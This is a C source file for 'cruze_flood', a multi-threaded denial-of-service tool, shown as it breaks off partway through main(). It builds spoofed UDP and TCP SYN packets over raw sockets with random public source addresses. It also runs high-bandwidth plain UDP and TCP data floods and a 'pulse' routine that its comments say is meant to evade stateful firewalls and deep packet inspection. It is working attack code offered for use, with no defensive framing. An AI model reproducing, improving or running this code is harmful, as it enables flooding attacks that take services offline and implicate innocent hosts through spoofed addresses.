/*
 * cruze_flood.c - Advanced Multi-Method Flood Tool with IP Spoofing
 * 
 * Features:
 *   - Raw socket IP spoofing (UDP flood with crafted headers)
 *   - TCP SYN flood with spoofed source IPs
 *   - CMWC4096 fast PRNG for random IP/port/payload generation
 *   - Multi-threaded with CPU affinity support
 *   - Configurable packet size, thread count, duration
 *   - Real-time statistics (packets/sec, total sent)
 *   - Batching for maximum throughput
 *   - Pulse mechanism to bypass stateful firewalls
 *
 * Build:
 *   gcc -O3 -pthread -march=native -flto -o cruze_flood cruze_flood.c
 *
 * Usage:
 *   sudo ./cruze_flood <target_ip> <port> <threads> [packet_size] [duration_sec] [method]
 *   Methods: udp, syn, udp_plain, tcp_plain, both (default: both)
 *   Note: 'udp_plain'/'tcp_plain' use standard sockets for maximum throughput (no spoofing).
 *         'udp' uses raw sockets for IP spoofing (lower bandwidth, higher bypass).
 *
 * Example:
 *   sudo ./cruze_flood 192.168.1.100 80 8 1200 30 both
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <signal.h>
#include <time.h>
#include <errno.h>
#include <sched.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <netinet/tcp.h>
#include <netinet/ip_icmp.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <arpa/inet.h>
#include <netdb.h>
#include <stdint.h>
#include <stdatomic.h>

/* ================================================================
 * CMWC4096 - High Performance Random Number Generator
 * Based on Complementary Multiply-with-Carry algorithm
 * Period: 2^131086 (extremely long)
 * About 4-5x faster than rand() with vastly better distribution
 * ================================================================ */
typedef struct {
    uint32_t Q[4096];
    uint32_t c;
    int i;
} cmwc_state;

static inline uint32_t cmwc_next(cmwc_state *state) {
    uint64_t t, a = 18782ULL;
    uint32_t x;
    state->i = (state->i + 1) & 4095;
    t = a * (uint64_t)state->Q[state->i] + state->c;
    state->c = (uint32_t)(t >> 32);
    x = (uint32_t)t + state->c;
    if (x < state->c) {
        x++;
        state->c++;
    }
    state->Q[state->i] = 0xfffffffe - x;
    return state->Q[state->i];
}

static void cmwc_init(cmwc_state *state) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t seed = (uint64_t)ts.tv_sec * 1000000000ULL + ts.tv_nsec;
    
    state->Q[0] = (uint32_t)seed;
    state->Q[1] = (uint32_t)(seed + 0x9e3779b9);
    state->Q[2] = (uint32_t)(seed + 0x9e3779b9 + 0x9e3779b9);
    for (int j = 3; j < 4096; j++)
        state->Q[j] = state->Q[j-3] ^ state->Q[j-2] ^ 0x9e3779b9 ^ j;
    state->c = 362436;
    state->i = 4095;
    
    // Warm-up: advance the state
    for (int j = 0; j < 100; j++)
        cmwc_next(state);
}

static inline uint32_t cmwc_range(cmwc_state *state, uint32_t min, uint32_t max) {
    return min + cmwc_next(state) % (max - min + 1);
}

static inline uint16_t cmwc_rand_port(cmwc_state *state) {
    return (uint16_t)(1024 + cmwc_next(state) % 64511);
}

/* Check if an IP is a public routable IPv4 address */
static int is_public_ip(uint32_t ip_n) {
    uint8_t *octets = (uint8_t *)&ip_n;
    
    // 0.0.0.0/8 - Local network
    if (octets[0] == 0) return 0;
    // 10.0.0.0/8 - Private network
    if (octets[0] == 10) return 0;
    // 100.64.0.0/10 - Carrier-grade NAT
    if (octets[0] == 100 && (octets[1] >= 64 && octets[1] <= 127)) return 0;
    // 127.0.0.0/8 - Loopback
    if (octets[0] == 127) return 0;
    // 169.254.0.0/16 - Link-local
    if (octets[0] == 169 && octets[1] == 254) return 0;
    // 172.16.0.0/12 - Private network
    if (octets[0] == 172 && (octets[1] >= 16 && octets[1] <= 31)) return 0;
    // 192.0.0.0/24 - IETF Protocol Assignments
    if (octets[0] == 192 && octets[1] == 0 && octets[2] == 0) return 0;
    // 192.0.2.0/24 - Documentation (TEST-NET-1)
    if (octets[0] == 192 && octets[1] == 0 && octets[2] == 2) return 0;
    // 192.168.0.0/16 - Private network
    if (octets[0] == 192 && octets[1] == 168) return 0;
    // 198.18.0.0/15 - Network benchmark tests
    if (octets[0] == 198 && (octets[1] == 18 || octets[1] == 19)) return 0;
    // 198.51.100.0/24 - Documentation (TEST-NET-2)
    if (octets[0] == 198 && octets[1] == 51 && octets[2] == 100) return 0;
    // 203.0.113.0/24 - Documentation (TEST-NET-3)
    if (octets[0] == 203 && octets[1] == 0 && octets[2] == 113) return 0;
    // 224.0.0.0/4 - Multicast
    if (octets[0] >= 224 && octets[0] <= 239) return 0;
    // 240.0.0.0/4 - Reserved
    if (octets[0] >= 240) return 0;
    
    return 1;
}

static inline uint32_t cmwc_rand_ip(cmwc_state *state) {
    uint32_t ip;
    do {
        ip = cmwc_next(state);
    } while (!is_public_ip(ip));
    return ip;
}

/* Fill buffer with random bytes */
static void fill_random(cmwc_state *state, uint8_t *buf, int len) {
    for (int i = 0; i < len; i++)
        buf[i] = (uint8_t)cmwc_next(state);
}

/* ================================================================
 * Checksum Calculation - Standard Internet Checksum
 * ================================================================ */
static uint16_t in_cksum(uint16_t *addr, int len) {
    uint32_t sum = 0;
    uint16_t answer = 0;
    uint16_t *w = addr;
    int nleft = len;
    
    while (nleft > 1) {
        sum += *w++;
        nleft -= 2;
    }
    
    if (nleft == 1) {
        *(uint8_t *)(&answer) = *(uint8_t *)w;
        sum += answer;
    }
    
    sum = (sum >> 16) + (sum & 0xffff);
    sum += (sum >> 16);
    answer = ~sum;
    return answer;
}

/* ================================================================
 * Pseudo header for UDP/TCP checksum calculation
 * ================================================================ */
struct pseudo_header {
    uint32_t source_address;
    uint32_t dest_address;
    uint8_t placeholder;
    uint8_t protocol;
    uint16_t udp_length;
};

/* ================================================================
 * IP Header structure (standard 20 bytes)
 * ================================================================ */
struct ipheader {
    uint8_t  iph_ihl : 4;
    uint8_t  iph_ver : 4;
    uint8_t  iph_tos;
    uint16_t iph_len;
    uint16_t iph_id;
    uint16_t iph_offset;
    uint8_t  iph_ttl;
    uint8_t  iph_protocol;
    uint16_t iph_chksum;
    uint32_t iph_sourceip;
    uint32_t iph_destip;
};

/* ================================================================
 * UDP Header structure
 * ================================================================ */
struct udpheader {
    uint16_t udph_srcport;
    uint16_t udph_destport;
    uint16_t udph_len;
    uint16_t udph_chksum;
};

/* ================================================================
 * TCP Header structure
 * ================================================================ */
struct tcpheader {
    uint16_t tcph_srcport;
    uint16_t tcph_destport;
    uint32_t tcph_seqnum;
    uint32_t tcph_acknum;
    uint8_t  tcph_reserved : 4;
    uint8_t  tcph_offset : 4;
    uint8_t  tcph_flags;
    uint16_t tcph_window;
    uint16_t tcph_chksum;
    uint16_t tcph_urgptr;
};

/* TCP Flags */
#define TH_FIN  0x01
#define TH_SYN  0x02
#define TH_RST  0x04
#define TH_PUSH 0x08
#define TH_ACK  0x10
#define TH_URG  0x20

/* ================================================================
 * Global Configuration
 * ================================================================ */
typedef struct {
    char target_ip[64];
    uint32_t target_addr;
    int target_port;
    int thread_count;
    int packet_size;
    int duration_sec;
    int method;          // 0=udp (spoof), 1=syn (spoof), 2=both (spoof), 3=udp_plain, 4=tcp_plain
    volatile int running;
    atomic_uint_fast64_t udp_packets;
    atomic_uint_fast64_t syn_packets;
    atomic_uint_fast64_t plain_packets;
    atomic_uint_fast64_t tcp_data_packets;
    struct timeval start_time;
} config_t;

static config_t config;

/* Thread-local state */
typedef struct {
    cmwc_state rng;
    uint8_t *packet_buf;
    int raw_sock;
    int thread_id;
} thread_ctx_t;

/* ================================================================
 * Signal handler for graceful shutdown
 * ================================================================ */
void handle_sigint(int sig) {
    (void)sig;
    config.running = 0;
}

/* ================================================================
 * Create a raw socket with IP_HDRINCL
 * ================================================================ */
int create_raw_socket(int protocol) {
    int sock = socket(AF_INET, SOCK_RAW, protocol);
    if (sock < 0) {
        fprintf(stderr, "[!] Failed to create raw socket: %s (need root?)\n", strerror(errno));
        return -1;
    }
    
    int one = 1;
    if (setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) < 0) {
        fprintf(stderr, "[!] Failed to set IP_HDRINCL: %s\n", strerror(errno));
        close(sock);
        return -1;
    }
    
    return sock;
}

/* ================================================================
 * Send a single spoofed UDP packet via raw socket
 * ================================================================ */
int send_spoofed_udp(thread_ctx_t *ctx, uint32_t src_ip, uint16_t src_port) {
    int sock = ctx->raw_sock;
    uint8_t *buf = ctx->packet_buf;
    // Handle random target port (port 0)
    uint16_t target_port = (config.target_port == 0) ? cmwc_rand_port(&ctx->rng) : (uint16_t)config.target_port;
    
    struct sockaddr_in dest;
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = config.target_addr;
    dest.sin_port = htons(target_port);
    memset(dest.sin_zero, 0, sizeof(dest.sin_zero));
    
    int total_len = sizeof(struct ipheader) + sizeof(struct udpheader) + config.packet_size;
    memset(buf, 0, total_len);
    
    // Fill payload with random data
    fill_random(&ctx->rng, buf + sizeof(struct ipheader) + sizeof(struct udpheader), config.packet_size);
    
    // --- IP Header ---
    struct ipheader *iph = (struct ipheader *)buf;
    iph->iph_ver = 4;
    iph->iph_ihl = 5;
    iph->iph_tos = 0;
    iph->iph_len = htons(total_len);
    iph->iph_id = htons((uint16_t)cmwc_next(&ctx->rng));
    iph->iph_offset = 0;
    iph->iph_ttl = cmwc_range(&ctx->rng, 64, 128);
    iph->iph_protocol = IPPROTO_UDP;
    iph->iph_chksum = 0;
    iph->iph_sourceip = src_ip;
    iph->iph_destip = config.target_addr;
    iph->iph_chksum = in_cksum((uint16_t *)iph, sizeof(struct ipheader));
    
    // --- UDP Header ---
    struct udpheader *udph = (struct udpheader *)(buf + sizeof(struct ipheader));
    udph->udph_srcport = htons(src_port);
    udph->udph_destport = htons(target_port);
    udph->udph_len = htons(sizeof(struct udpheader) + config.packet_size);
    udph->udph_chksum = 0;
    
    // --- UDP Checksum (with pseudo header) ---
    struct pseudo_header psh;
    psh.source_address = src_ip;
    psh.dest_address = config.target_addr;
    psh.placeholder = 0;
    psh.protocol = IPPROTO_UDP;
    psh.udp_length = htons(sizeof(struct udpheader) + config.packet_size);
    
    int psh_size = sizeof(struct pseudo_header) + sizeof(struct udpheader) + config.packet_size;
    uint8_t *pseudogram = malloc(psh_size);
    if (!pseudogram) return -1;
    
    memcpy(pseudogram, &psh, sizeof(struct pseudo_header));
    memcpy(pseudogram + sizeof(struct pseudo_header), udph, sizeof(struct udpheader) + config.packet_size);
    udph->udph_chksum = in_cksum((uint16_t *)pseudogram, psh_size);
    free(pseudogram);
    
    // Send
    if (sendto(sock, buf, total_len, 0, (struct sockaddr *)&dest, sizeof(dest)) < 0) {
        return -1;
    }
    
    return 0;
}

/* ================================================================
 * Send a single spoofed TCP SYN packet via raw socket
 * ================================================================ */
int send_spoofed_syn(thread_ctx_t *ctx, uint32_t src_ip, uint16_t src_port) {
    int sock = ctx->raw_sock;
    uint8_t *buf = ctx->packet_buf;
    int total_len = sizeof(struct ipheader) + sizeof(struct tcpheader);
    
    // Handle random target port (port 0)
    uint16_t target_port = (config.target_port == 0) ? cmwc_rand_port(&ctx->rng) : (uint16_t)config.target_port;

    struct sockaddr_in dest;
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = config.target_addr;
    dest.sin_port = htons(target_port);
    memset(dest.sin_zero, 0, sizeof(dest.sin_zero));
    
    memset(buf, 0, total_len + 20); // 20 for options
    
    // --- IP Header ---
    struct ipheader *iph = (struct ipheader *)buf;
    iph->iph_ver = 4;
    iph->iph_ihl = 5;
    iph->iph_tos = 0;
    iph->iph_len = htons(total_len + 20);
    iph->iph_id = htons((uint16_t)cmwc_next(&ctx->rng));
    iph->iph_offset = 0;
    iph->iph_ttl = cmwc_range(&ctx->rng, 64, 128);
    iph->iph_protocol = IPPROTO_TCP;
    iph->iph_chksum = 0;
    iph->iph_sourceip = src_ip;
    iph->iph_destip = config.target_addr;
    iph->iph_chksum = in_cksum((uint16_t *)iph, sizeof(struct ipheader));

    // --- TCP Header ---
    struct tcpheader *tcph = (struct tcpheader *)(buf + sizeof(struct ipheader));
    tcph->tcph_srcport = htons(src_port);
    tcph->tcph_destport = htons(target_port);
    tcph->tcph_seqnum = htonl(cmwc_next(&ctx->rng));
    tcph->tcph_acknum = 0;
    tcph->tcph_reserved = 0;
    tcph->tcph_offset = 10;  // 10 * 4 = 40 bytes (20 header + 20 options)
    tcph->tcph_flags = TH_SYN;
    tcph->tcph_window = htons(cmwc_range(&ctx->rng, 1024, 65535));
    tcph->tcph_chksum = 0;
    tcph->tcph_urgptr = 0;

    // --- TCP Options (Fingerprinting Bypass) ---
    uint8_t *options = buf + sizeof(struct ipheader) + sizeof(struct tcpheader);
    // MSS: 1460
    options[0] = 0x02; options[1] = 0x04; options[2] = 0x05; options[3] = 0xb4;
    // SACK Permitted
    options[4] = 0x04; options[5] = 0x02;
    // Timestamps
    options[6] = 0x08; options[7] = 0x0a;
    uint32_t ts_val = cmwc_next(&ctx->rng);
    memcpy(options + 8, &ts_val, 4);
    memset(options + 12, 0, 4);
    // Window Scale: 7
    options[16] = 0x01; // NOP
    options[17] = 0x03; options[18] = 0x03; options[19] = 0x07;

    // --- TCP Checksum (with pseudo header) ---
    struct pseudo_header psh;
    psh.source_address = src_ip;
    psh.dest_address = config.target_addr;
    psh.placeholder = 0;
    psh.protocol = IPPROTO_TCP;
    psh.udp_length = htons(sizeof(struct tcpheader) + 20);

    int psh_size = sizeof(struct pseudo_header) + sizeof(struct tcpheader) + 20;
    uint8_t *pseudogram = malloc(psh_size);
    if (!pseudogram) return -1;

    memcpy(pseudogram, &psh, sizeof(struct pseudo_header));
    memcpy(pseudogram + sizeof(struct pseudo_header), tcph, sizeof(struct tcpheader) + 20);
    tcph->tcph_chksum = in_cksum((uint16_t *)pseudogram, psh_size);
    free(pseudogram);

    total_len = sizeof(struct ipheader) + sizeof(struct tcpheader) + 20;
    iph->iph_len = htons(total_len);
    iph->iph_chksum = 0;
    iph->iph_chksum = in_cksum((uint16_t *)iph, sizeof(struct ipheader));
    
    // Send
    if (sendto(sock, buf, total_len, 0, (struct sockaddr *)&dest, sizeof(dest)) < 0) {
        return -1;
    }
    
    return 0;
}

/* ================================================================
 * UDP Flood Worker Thread
 * ================================================================ */
void *udp_worker(void *arg) {
    thread_ctx_t *ctx = (thread_ctx_t *)arg;
    
    // Pin thread to CPU core for maximum performance
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(ctx->thread_id % sysconf(_SC_NPROCESSORS_ONLN), &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);
    
    // Create raw socket
    ctx->raw_sock = create_raw_socket(IPPROTO_RAW);
    if (ctx->raw_sock < 0) {
        return NULL;
    }
    
    // Allocate packet buffer (max MTU size)
    ctx->packet_buf = malloc(65535);
    if (!ctx->packet_buf) {
        close(ctx->raw_sock);
        return NULL;
    }
    
    // Performance: local references to avoid global lookups
    uint32_t target_port_n = htons(config.target_port);
    (void)target_port_n;
    
    int batch_size = 500;
    int packets_in_batch = 0;
    uint32_t current_src_ip = cmwc_rand_ip(&ctx->rng);
    uint16_t current_src_port = cmwc_rand_port(&ctx->rng);
    
    while (config.running) {
        // Send spoofed UDP packet
        if (send_spoofed_udp(ctx, current_src_ip, current_src_port) == 0) {
            atomic_fetch_add(&config.udp_packets, 1);
            packets_in_batch++;
        }
        
        // Rotate source IP and port every batch to maximize spoof variety
        if (packets_in_batch >= batch_size) {
            current_src_ip = cmwc_rand_ip(&ctx->rng);
            current_src_port = cmwc_rand_port(&ctx->rng);
            packets_in_batch = 0;
        }
    }
    
    free(ctx->packet_buf);
    close(ctx->raw_sock);
    return NULL;
}

/* ================================================================
 * TCP SYN Flood Worker Thread
 * ================================================================ */
void *syn_worker(void *arg) {
    thread_ctx_t *ctx = (thread_ctx_t *)arg;
    
    // Pin thread to CPU core
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(ctx->thread_id % sysconf(_SC_NPROCESSORS_ONLN), &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);
    
    // Create raw socket
    ctx->raw_sock = create_raw_socket(IPPROTO_RAW);
    if (ctx->raw_sock < 0) {
        return NULL;
    }
    
    // Allocate packet buffer
    ctx->packet_buf = malloc(65535);
    if (!ctx->packet_buf) {
        close(ctx->raw_sock);
        return NULL;
    }
    
    int batch_size = 500;
    int packets_in_batch = 0;
    uint32_t current_src_ip = cmwc_rand_ip(&ctx->rng);
    uint16_t current_src_port = cmwc_rand_port(&ctx->rng);
    
    // OVH-Pulse counter: periodically create a legitimate TCP connection
    // to trick stateful firewalls into thinking traffic is legitimate
    int pulse_counter = 0;
    int pulse_interval = 10000;
    
    while (config.running) {
        // Send spoofed SYN packet
        if (send_spoofed_syn(ctx, current_src_ip, current_src_port) == 0) {
            atomic_fetch_add(&config.syn_packets, 1);
            packets_in_batch++;
            pulse_counter++;
        }
        
        // Rotate source IP and port
        if (packets_in_batch >= batch_size) {
            current_src_ip = cmwc_rand_ip(&ctx->rng);
            current_src_port = cmwc_rand_port(&ctx->rng);
            packets_in_batch = 0;
        }
        
        // Pulse: occasionally perform a real TCP handshake to bypass
        // stateful inspection / DPI. This makes the flood appear
        // as legitimate traffic mixed with spoofed packets.
        if (pulse_counter >= pulse_interval) {
            int pulse_sock = socket(AF_INET, SOCK_STREAM, 0);
            if (pulse_sock >= 0) {
                struct sockaddr_in pulse_addr;
                pulse_addr.sin_family = AF_INET;
                pulse_addr.sin_addr.s_addr = config.target_addr;
                pulse_addr.sin_port = htons(config.target_port);
                
                // Quick connect and drop - just enough to look real
                struct timeval tv = {0, 1000};
                setsockopt(pulse_sock, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
                connect(pulse_sock, (struct sockaddr *)&pulse_addr, sizeof(pulse_addr));
                close(pulse_sock);
            }
            pulse_counter = 0;
        }
    }
    
    free(ctx->packet_buf);
    close(ctx->raw_sock);
    return NULL;
}

/* ================================================================
 * UDP Plain Worker (No spoofing, Max Bandwidth 2Gbps+)
 * ================================================================ */
void *udp_plain_worker(void *arg) {
    thread_ctx_t *ctx = (thread_ctx_t *)arg;
    
    // Pin thread to CPU core
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(ctx->thread_id % sysconf(_SC_NPROCESSORS_ONLN), &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);
    
    // Create standard UDP socket (Allows Hardware Offloading)
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock < 0) return NULL;
    
    // Set large send buffer for max speed
    int buf_size = 2 * 1024 * 1024;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &buf_size, sizeof(buf_size));
    
    struct sockaddr_in dest;
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = config.target_addr;
    dest.sin_port = htons(config.target_port);
    
    // Pre-generate a batch of payloads to avoid calling fill_random too often
    int vlen = 64; // Batch size for sendmmsg
    struct mmsghdr msgs[vlen];
    struct iovec iovecs[vlen];
    uint8_t *buffers = malloc(vlen * config.packet_size);
    
    memset(msgs, 0, sizeof(msgs));
    for (int i = 0; i < vlen; i++) {
        iovecs[i].iov_base = buffers + (i * config.packet_size);
        iovecs[i].iov_len = config.packet_size;
        msgs[i].msg_hdr.msg_iov = &iovecs[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
        msgs[i].msg_hdr.msg_name = &dest;
        msgs[i].msg_hdr.msg_namelen = sizeof(dest);
        fill_random(&ctx->rng, (uint8_t *)iovecs[i].iov_base, config.packet_size);
    }
    
    while (config.running) {
        // sendmmsg sends multiple packets with ONE system call (Massive speed boost)
        int sent = sendmmsg(sock, msgs, vlen, 0);
        if (sent > 0) {
            atomic_fetch_add(&config.plain_packets, sent);
        }
        
        // Occasionally rotate payload bits to maintain entropy
        if (cmwc_next(&ctx->rng) % 100 == 0) {
            fill_random(&ctx->rng, (uint8_t *)iovecs[cmwc_next(&ctx->rng) % vlen].iov_base, config.packet_size);
        }
    }
    
    free(buffers);
    close(sock);
    return NULL;
}

/* ================================================================
 * TCP Plain Worker (High-Speed Data Flood, No spoofing)
 * ================================================================ */
void *tcp_plain_worker(void *arg) {
    thread_ctx_t *ctx = (thread_ctx_t *)arg;
    
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(ctx->thread_id % sysconf(_SC_NPROCESSORS_ONLN), &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);
    
    uint8_t *payload = malloc(config.packet_size);
    fill_random(&ctx->rng, payload, config.packet_size);
    
    struct sockaddr_in dest;
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = config.target_addr;
    dest.sin_port = htons(config.target_port);
    
    while (config.running) {
        int sock = socket(AF_INET, SOCK_STREAM, 0);
        if (sock < 0) {
            usleep(1000);
            continue;
        }
        
        // Set options for maximum speed
        int one = 1;
        setsockopt(sock, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
        setsockopt(sock, IPPROTO_TCP, TCP_QUICKACK, &one, sizeof(one));
        
        // Very short timeout for aggressive cycling
        struct timeval tv = {0, 200000}; // 200ms timeout
        setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
        setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
        
        if (connect(sock, (struct sockaddr *)&dest, sizeof(dest)) == 0) {
            // Established! Dump data as fast as possible
            while (config.running) {
                if (send(sock, payload, config.packet_size, MSG_NOSIGNAL) <= 0) {
                    break;
                }
                atomic_fetch_add(&config.tcp_data_packets, 1);
            }
        }
        close(sock);
    }
    
    free(payload);
    return NULL;
}

/* ================================================================
 * Statistics Printer Thread
 * ================================================================ */
void *stats_printer(void *arg) {
    (void)arg;
    
    struct timeval last_time, now;
    uint64_t last_udp = 0, last_syn = 0, last_plain = 0, last_tcp_data = 0;
    uint64_t current_udp, current_syn, current_plain, current_tcp_data;
    
    gettimeofday(&last_time, NULL);
    last_udp = atomic_load(&config.udp_packets);
    last_syn = atomic_load(&config.syn_packets);
    last_plain = atomic_load(&config.plain_packets);
    last_tcp_data = atomic_load(&config.tcp_data_packets);
    
    while (config.running) {
        sleep(1);
        
        gettimeofday(&now, NULL);
        double elapsed = (now.tv_sec - last_time.tv_sec) + 
                        (now.tv_usec - last_time.tv_usec) / 1000000.0;
        
        current_udp = atomic_load(&config.udp_packets);
        current_syn = atomic_load(&config.syn_packets);
        current_plain = atomic_load(&config.plain_packets);
        current_tcp_data = atomic_load(&config.tcp_data_packets);
        
        if (elapsed > 0) {
            double udp_rate = (current_udp - last_udp) / elapsed;
            double syn_rate = (current_syn - last_syn) / elapsed;
            double plain_rate = (current_plain - last_plain) / elapsed;
            double tcp_data_rate = (current_tcp_data - last_tcp_data) / elapsed;
            double total_rate = udp_rate + syn_rate + plain_rate + tcp_data_rate;
            
            printf("\r[+] CRUZE v2.2 | UDP-S: %6.0f | SYN-S: %6.0f | PLAIN: %6.0f | TCP-D: %6.0f | Total: %6.0f pkts/s",
                   udp_rate, syn_rate, plain_rate, tcp_data_rate, total_rate);
            fflush(stdout);
        }
        
        last_time = now;
        last_udp = current_udp;
        last_syn = current_syn;
        last_plain = current_plain;
        last_tcp_data = current_tcp_data;
    }
    
    return NULL;
}

/* ================================================================
 * Print Banner
 * ================================================================ */
void print_banner(void) {
    printf("\n");
    printf("  ██████╗██████╗ ██╗   ██╗███████╗███████╗\n");
    printf(" ██╔════╝██╔══██╗██║   ██║╚══███╔╝██╔════╝\n");
    printf(" ██║     ██████╔╝██║   ██║  ███╔╝ █████╗  \n");
    printf(" ██║     ██╔══██╗██║   ██║ ███╔╝  ██╔══╝  \n");
    printf(" ╚██████╗██║  ██║╚██████╔╝███████╗███████╗\n");
    printf("  ╚═════╝╚═╝  ╚═╝ ╚═════╝ ╚══════╝╚══════╝\n");
    printf("  Advanced Multi-Method Flood Tool v2.4\n");
    printf("  CMWC4096 RNG | Raw & Standard Sockets | CPU Affinity\n");
    printf("  Methods: UDP Spoof, SYN Spoof, UDP Plain, TCP Plain\n\n");
}

/* ================================================================
 * Main - Entry Point
 * ================================================================ */
int main(int argc, char *argv[]) {
    print_banner();
    
    // Parse arguments
    if (argc < 4) {
        fprintf(stderr, "Usage: %s <target_ip> <port> <threads> [packet_size] [duration_sec] [method]\n", argv[0]);
        fprintf(stderr, "  method: udp, syn, udp_plain, tcp_plain, both (default: both)\n");
        fprintf(stderr, "  packet_size default: 1200 (UDP/TCP Plain only, SYN uses 40 bytes)\n");
        fprintf(stderr, "  duration_sec default: 0 (unlimited)\n\n");
        fprintf(stderr, "Example: sudo %s 192.168.1.100 80 8 1200 30 udp_plain\n", argv[0]);
        return 1;
    }
    
    // Check root
    if (geteuid() != 0) {
        fprintf(stderr, "[!] Root privileges required for raw sockets. Run with sudo.\n");
        return 1;
    }
    
    strncpy(config.target_ip, argv[1], sizeof(config.target_ip) - 1);
    
    struct hostent *he = gethostbyname(config.target_ip);
    if (he == NULL) {
        fprintf(stderr, "[!] Failed to resolve hostname: %s\n", config.target_ip);
        return 1;
    }
    config.target_addr = ((struct in_addr *)he->h_addr_list[0])->s_addr;
    
    config.target_port = atoi(argv[2]);
    config.thread_count = atoi(argv[3]);
    
    if (config.thread_count < 1) config.thread_count = 1;
    if (config.thread_count > 256) config.thread_count = 256;
    
    config.packet_size = (argc > 4) ? atoi(argv[4]) : 1200;
    if (config.packet_size < 1) config.packet_size = 1;
    if (config.packet_size > 1400) config.packet_size = 1400;
    
    config.duration_sec = (argc > 5) ? atoi(argv[5]) : 0;
    
    config.method = 2; // both by default
    if (argc > 6) {
        if (strcmp(argv[6], "udp") == 0) config.method = 0;
        else if (strcmp(argv[6], "syn") == 0) config.method = 1;
        else if (strcmp(argv[6], "udp_plain") == 0) config.method = 3;
        else if (strcmp(argv[6], "tcp_plain") == 0) config.method = 4;
        else config.method = 2;
    }
    
    config.running = 1;
    atomic_init(&config.udp_packets, 0);
    atomic_init(&config.syn_packets, 0);
    atomic_init(&config.plain_packets, 0);
    atomic_init(&config.tcp_data_packets, 0);
    
    // Setup signal handler
    signal(SIGINT, handle_sigint);
    
    // Print config
    char ip_str[INET_ADDRSTRLEN];
    inet_ntop(AF_INET, &config.target_addr, ip_str, sizeof(ip_str));
    
    char method_str[32];
    if (config.method == 0) sprintf(method_str, "UDP Spoof");
    else if (config.method == 1) sprintf(method_str, "SYN Spoof");
    else if (config.method == 2) sprintf(method_str, "UDP+SYN Spoof");
    else if (config.method == 3) sprintf(method_str, "UDP Plain (Max BW)");
    else sprintf(method_str, "TCP Plain (Data)");
    
    printf("[+] Target      : %s : %d\n", ip_str, config.target_port);
    printf("[+] Threads     : %d\n", config.thread_count);
    printf("[+] Method      : %s\n", method_str);
    printf("[+] Packet Size : %d bytes\n", config.packet_size);
    printf("[+] Duration    : %s\n", config.duration_sec > 0 ? 
           (char []){config.duration_sec/60/10+'0',config.duration_sec/60%10+'0','m',':',config.duration_sec%60/10+'0',config.duration_sec%60%10+'0','s',0} : "Unlimited");
    printf("[+] RNG         : CMWC4096 (period ~2^131086)\n");
    printf("[+] Spoofing    : Full IP + Port randomization per batch\n\n");
    printf("[*] Starting attack... Press Ctrl+C to stop.\n\n");
    
    gettimeofday(&config.start_time, NULL);
    
    // Calculate how many threads per method
    int udp_threads = 0, syn_threads = 0, plain_threads = 0, tcp_plain_threads = 0;
    if (config.method == 0) udp_threads = config.thread_count;
    else if (config.method == 1) syn_threads = config.thread_count;
    else if (config.method == 3) plain_threads = config.thread_count;
    else if (config.method == 4) tcp_plain_threads = config.thread_count;
    else {
        udp_threads = config.thread_count / 2;
        syn_threads = config.thread_count - udp_threads;
        if (udp_threads < 1) udp_threads = 1;
        if (syn_threads < 1) syn_threads = 1;
    }
    
    int total_threads = udp_threads + syn_threads + plain_threads + tcp_plain_threads + 1; // +1 for stats
    pthread_t *threads = malloc(sizeof(pthread_t) * total_threads);
    thread_ctx_t *ctxs = malloc(sizeof(thread_ctx_t) * total_threads);
    if (!threads || !ctxs) {
        fprintf(stderr, "[!] Memory allocation failed\n");
        return 1;
    }
    
    int thread_idx = 0;
    
    // Launch UDP workers
    for (int i = 0; i < udp_threads; i++) {
        ctxs[thread_idx].thread_id = thread_idx;
        cmwc_init(&ctxs[thread_idx].rng);
        ctxs[thread_idx].packet_buf = NULL;
        ctxs[thread_idx].raw_sock = -1;
        pthread_create(&threads[thread_idx], NULL, udp_worker, &ctxs[thread_idx]);
        thread_idx++;
    }
    
    // Launch SYN workers
    for (int i = 0; i < syn_threads; i++) {
        ctxs[thread_idx].thread_id = thread_idx;
        cmwc_init(&ctxs[thread_idx].rng);
        ctxs[thread_idx].packet_buf = NULL;
        ctxs[thread_idx].raw_sock = -1;
        pthread_create(&threads[thread_idx], NULL, syn_worker, &ctxs[thread_idx]);
        thread_idx++;
    }
    
    // Launch Plain workers
    for (int i = 0; i < plain_threads; i++) {
        ctxs[thread_idx].thread_id = thread_idx;
        cmwc_init(&ctxs[thread_idx].rng);
        ctxs[thread_idx].packet_buf = NULL;
        ctxs[thread_idx].raw_sock = -1;
        pthread_create(&threads[thread_idx], NULL, udp_plain_worker, &ctxs[thread_idx]);
        thread_idx++;
    }
    
    // Launch TCP Plain workers
    for (int i = 0; i < tcp_plain_threads; i++) {
        ctxs[thread_idx].thread_id = thread_idx;
        cmwc_init(&ctxs[thread_idx].rng);
        ctxs[thread_idx].packet_buf = NULL;
        ctxs[thread_idx].raw_sock = -1;
        pthread_create(&threads[thread_idx], NULL, tcp_plain_worker, &ctxs[thread_idx]);
        thread_idx++;
    }
    
    // Launch stats printer
